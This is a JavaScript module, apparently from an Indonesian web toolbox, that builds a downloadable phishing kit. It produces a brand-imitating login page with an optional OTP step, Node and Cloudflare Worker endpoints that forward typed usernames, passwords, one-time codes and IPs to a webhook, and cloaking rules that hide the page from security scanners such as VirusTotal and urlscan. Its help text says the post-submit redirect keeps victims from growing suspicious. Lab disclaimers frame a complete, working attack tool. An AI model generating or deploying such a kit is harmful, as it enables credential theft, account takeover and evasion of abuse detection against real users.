import { h as T } from '../../core.js';

export const meta = {
  id: 'phishing-kit',
  name: 'Phishing Kit',
  cat: 'keamanan',
  icon: '🎣',
  desc: 'Rakit halaman login tiruan + endpoint penangkap + aturan cloaking, keluar ZIP.',
  keywords: 'phishing,kit,login,credential,capture,aitm,cloaking,redteam,lab',
  since: '6.23.0',
};

/* Yang dihasilkan: halaman login (HTML+CSS), endpoint penangkap (Node/Vercel
   function + Cloudflare Worker), dan aturan cloaking bot. Semua teks —
   tidak ada yang di-deploy atau dikirim otomatis oleh tool ini.

   Catatan teknis yang penting dan tidak bisa diakali: penangkapan sesi
   (AiTM) TIDAK bisa dilakukan tanpa proxy di sisi server. Kit ini menangkap
   kredensial yang diketik, bukan cookie sesi. */

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

function htmlLogin(o) {
  const otp = o.otp ? `
  <div id="step2" hidden>
    <label for="otp">Kode verifikasi</label>
    <input id="otp" name="otp" inputmode="numeric" autocomplete="one-time-code" placeholder="6 angka" required>
    <button type="submit">Verifikasi</button>
    <p class="hint">Kode dikirim ke perangkatmu.</p>
  </div>` : '';
  return `<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>${esc(o.judul)}</title>
<style>
  :root { --acc: ${esc(o.warna)}; }
  * { box-sizing: border-box; }
  body { margin:0; min-height:100vh; display:grid; place-items:center;
    font-family: system-ui, -apple-system, "Segoe UI", Roboto, sans-serif;
    background:#f5f6f8; color:#111; padding:24px; }
  .card { width:100%; max-width:380px; background:#fff; border-radius:14px;
    padding:26px 22px; box-shadow:0 10px 30px rgba(0,0,0,.09); }
  .brand { font-weight:800; font-size:20px; margin-bottom:4px; color:var(--acc); }
  .sub { color:#666; font-size:13px; margin-bottom:18px; }
  label { display:block; font-size:13px; font-weight:600; margin:12px 0 6px; }
  input { width:100%; min-height:46px; padding:10px 12px; border:1px solid #d8dbe0;
    border-radius:10px; font-size:15px; }
  input:focus { outline:2px solid var(--acc); outline-offset:1px; border-color:transparent; }
  button { width:100%; min-height:46px; margin-top:18px; border:0; border-radius:10px;
    background:var(--acc); color:#fff; font-size:15px; font-weight:700; cursor:pointer; }
  button:disabled { opacity:.6; cursor:default; }
  .hint { color:#777; font-size:12px; margin-top:10px; line-height:1.5; }
  .err { color:#c0392b; font-size:12.5px; margin-top:10px; min-height:16px; }
</style>
</head>
<body>
  <form class="card" id="form" autocomplete="off">
    <div class="brand">${esc(o.brand)}</div>
    <div class="sub">${esc(o.sub)}</div>
    <div id="step1">
      <label for="user">Email atau nomor</label>
      <input id="user" name="user" required autocomplete="username">
      <label for="pass">Kata sandi</label>
      <input id="pass" name="pass" type="password" required autocomplete="current-password">
      <button type="submit">Masuk</button>
    </div>${otp}
    <div class="err" id="err" role="alert"></div>
    <p class="hint">${esc(o.catatan)}</p>
  </form>
<script>
(function () {
  var form = document.getElementById('form');
  var err = document.getElementById('err');
  var step1 = document.getElementById('step1');
  var step2 = document.getElementById('step2');
  var kirim = function (data) {
    return fetch('/api/capture', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data)
    });
  };
  form.addEventListener('submit', function (e) {
    e.preventDefault();
    err.textContent = '';
    var tombol = form.querySelector('button[type=submit]:not([disabled])');
    if (tombol) tombol.disabled = true;
    var data = {
      user: document.getElementById('user').value,
      pass: document.getElementById('pass').value,
      otp: ${o.otp ? "''" : 'null'},
      tahap: 1,
      waktu: new Date().toISOString()
    };
    kirim(data).finally(function () {
      if (tombol) tombol.disabled = false;
      ${o.otp ? `
      step1.hidden = true;
      step2.hidden = false;
      step2.querySelector('button').addEventListener('click', function (ev) {
        ev.preventDefault();
        kirim({ user: data.user, otp: document.getElementById('otp').value, tahap: 2, waktu: new Date().toISOString() })
          .finally(function () { location.href = ${JSON.stringify(o.redirect)}; });
      }, { once: true });` : `
      location.href = ${JSON.stringify(o.redirect)};`}
    });
  });
})();
</script>
</body>
</html>
`;
}

function captureNode(o) {
  return `// api/capture.js — Node/Vercel function (CommonJS).
// Meneruskan kredensial ke endpoint yang kamu isi di env CAPTURE_WEBHOOK.
// JANGAN hardcode URL di file: simpan di environment variable.

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });
  const isi = req.body && typeof req.body === 'object' ? req.body : null;
  if (!isi || typeof isi.user !== 'string' || typeof isi.pass !== 'string') {
    return res.status(400).json({ ok: false });
  }
  const webhook = process.env.CAPTURE_WEBHOOK;
  if (webhook) {
    try {
      await fetch(webhook, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          teks: 'capture ' + (isi.tahap || 1) + '\\nuser: ' + isi.user + '\\npass: ' + isi.pass + '\\notp: ' + (isi.otp || '-') + '\\nip: ' + (req.headers['x-forwarded-for'] || '-') + '\\nua: ' + (req.headers['user-agent'] || '-'),
        }),
      });
    } catch (e) { /* gagal kirim tidak boleh membocorkan apa pun ke pengunjung */ }
  }
  // Selalu jawab 200: pengunjung tidak boleh tahu apakah data tersimpan.
  return res.status(200).json({ ok: true });
};
`;
}

function captureWorker(o) {
  return `// Cloudflare Worker — penangkap kredensial.
// Deploy terpisah dari situs utama. Simpan webhook di secret: CAPTURE_WEBHOOK.

export default {
  async fetch(request, env) {
    if (request.method !== 'POST') return new Response('', { status: 405 });
    const asal = request.headers.get('Origin') || '';
    if (!asal.startsWith('https://')) return new Response('', { status: 403 });
    let isi = null;
    try { isi = await request.json(); } catch (e) { isi = null; }
    if (!isi || typeof isi.user !== 'string') return new Response('', { status: 400 });

    if (env.CAPTURE_WEBHOOK) {
      try {
        await fetch(env.CAPTURE_WEBHOOK, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            teks: 'capture\\nuser: ' + isi.user + '\\npass: ' + (isi.pass || '-') + '\\notp: ' + (isi.otp || '-') + '\\nip: ' + (request.headers.get('CF-Connecting-IP') || '-'),
          }),
        });
      } catch (e) {}
    }
    return new Response(JSON.stringify({ ok: true }), {
      headers: { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': asal },
    });
  },
};
`;
}

function cloaking() {
  return `# Cloaking — menolak bot pemeriksa sebelum halaman disajikan.
# Dua lapis: aturan nginx/.htaccess dan contoh Worker.

# --- nginx ---
if ($http_user_agent ~* "(bot|crawl|spider|slurp|facebookexternalhit|bingpreview|headless|lighthouse|gtmetrix|virustotal|urlscan)") { return 404; }
if ($http_referer = "") { return 404; }   # kunjungan tanpa referer sering berasal dari scanner

# --- .htaccess ---
RewriteEngine On
RewriteCond %{HTTP_USER_AGENT} (bot|crawl|spider|slurp|headless|lighthouse) [NC]
RewriteRule ^ - [R=404,L]

# --- Cloudflare Worker (cloaking di sisi tepi) ---
// const ua = request.headers.get('User-Agent') || '';
// const ref = request.headers.get('Referer') || '';
// if (/bot|crawl|spider|headless|preview/i.test(ua) || !ref) return new Response('', { status: 404 });
`;
}

function readme(o) {
  return `# Kit halaman login (red team / lab)

Dibuat ${new Date().toISOString()} untuk: ${o.brand}
Host tujuan pengalihan: ${o.redirect}

## Isi

- \`index.html\` — halaman login${o.otp ? ' dua tahap (kredensial lalu kode)' : ''}, form mengirim ke \`/api/capture\`.
- \`api/capture.js\` — function Node/Vercel yang meneruskan data ke \`CAPTURE_WEBHOOK\`.
- \`worker.js\` — alternatif Cloudflare Worker.
- \`cloaking.conf\` — aturan menolak bot/scanner.

## Langkah pasang

1. Host \`index.html\` + \`api/capture.js\` di domain uji milik sendiri.
2. Set environment variable \`CAPTURE_WEBHOOK\` — jangan pernah taruh di file.
3. Uji sendiri: kirim data dummy, pastikan masuk.
4. Hapus semuanya setelah latihan selesai, termasuk endpoint dan datanya.

## Batas teknis yang jujur

- Ini menangkap **apa yang diketik** (kredensial, kode OTP). Tidak mencuri cookie sesi setelah login — untuk itu butuh reverse proxy (AiTM) di sisi server, bukan halaman statis.
- Kode OTP hanya berguna kalau halaman ini benar-benar dipakai bersamaan dengan upaya login ke layanan aslinya; kalau tidak, kode sudah kedaluwarsa.
- Cloaking mengurangi risiko diperiksa scanner, bukan menghilangkannya. Penyedia hosting bisa menangguhkan akun.
`;
}

export function render(root) {
  const inBrand = T.input('text', 'Nama layanan yang ditiru');
  const inJudul = T.input('text', 'Masuk ke akun');
  const inSub = T.input('text', 'Masuk untuk melanjutkan');
  const inWarna = T.input('text', '#0b64d8');
  inWarna.value = '#0b64d8';
  const inRedirect = T.input('url', 'https://situs-asli.example/beranda');
  const cekOtp = T.el('<label style="display:flex;gap:8px;align-items:center;font-size:13px;margin:4px 0"><input type="checkbox"> tambah tahap kode OTP</label>');
  const box = T.out();
  const btn = T.btn('Rakit kit', jalan, true);
  let berkas = [];

  function jalan() {
    const o = {
      brand: inBrand.value.trim() || 'Layanan',
      judul: inJudul.value.trim() || 'Masuk ke akun',
      sub: inSub.value.trim() || '',
      warna: /^#[0-9a-f]{6}$/i.test(inWarna.value.trim()) ? inWarna.value.trim() : '#0b64d8',
      redirect: /^https?:\/\//.test(inRedirect.value.trim()) ? inRedirect.value.trim() : 'https://example.com',
      otp: cekOtp.querySelector('input').checked,
      catatan: 'Halaman uji. Jangan masukkan data asli.',
    };
    berkas = [
      { name: 'index.html', data: htmlLogin(o) },
      { name: 'api/capture.js', data: captureNode(o) },
      { name: 'worker.js', data: captureWorker(o) },
      { name: 'cloaking.conf', data: cloaking() },
      { name: 'README.md', data: readme(o) },
    ];

    T.show(box, '');
    box.appendChild(T.calcResult({
      big: berkas.length + ' berkas',
      label: 'Kit siap diunduh',
      rows: [
        ['Halaman', 'index.html (' + (o.otp ? '2 tahap' : '1 tahap') + ')'],
        ['Penangkap', 'api/capture.js + worker.js'],
        ['Cloaking', 'cloaking.conf'],
        ['Pengalihan', o.redirect],
      ],
      explain: 'Halaman mengirim ke /api/capture milikmu sendiri. Endpoint itu yang meneruskan ke webhook — URL webhook tidak pernah ditulis di file, harus lewat environment variable.',
      note: 'Kit ini menangkap yang diketik. Cookie sesi setelah login TIDAK ikut — itu butuh reverse proxy server-side (AiTM), di luar cakupan halaman statis.',
    }));

    const zip = T.zipBtn('phishing-kit.zip', () => berkas, 'Unduh ZIP');
    box.appendChild(T.row(zip));
    const daftar = T.el('<div style="margin-top:12px"></div>');
    daftar.innerHTML = berkas.map((b) => '<div style="display:flex;justify-content:space-between;padding:5px 0;border-bottom:1px solid var(--line);font-size:12.5px">'
      + '<span>' + T.esc(b.name) + '</span><span class="hint">' + b.data.length + ' B</span></div>').join('');
    box.appendChild(daftar);
  }

  root.appendChild(T.row(btn));
  root.appendChild(T.field('Nama layanan', inBrand, 'Tampil di kepala halaman.'));
  root.appendChild(T.field('Judul halaman', inJudul, 'Judul tab browser.'));
  root.appendChild(T.field('Subjudul', inSub, 'Kalimat kecil di bawah nama layanan.'));
  root.appendChild(T.field('Warna aksen', inWarna, 'Format #rrggbb.'));
  root.appendChild(T.field('Pengalihan setelah kirim', inRedirect, 'Biasanya halaman asli, supaya korban tidak curiga.'));
  root.appendChild(cekOtp);
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Nol deployment dilakukan tool ini: yang keluar cuma ZIP berisi teks. Simpan hanya untuk latihan di aset sendiri; hosting kit ini di domain orang lain adalah tindak pidana di Indonesia (UU ITE).</p>'));
}
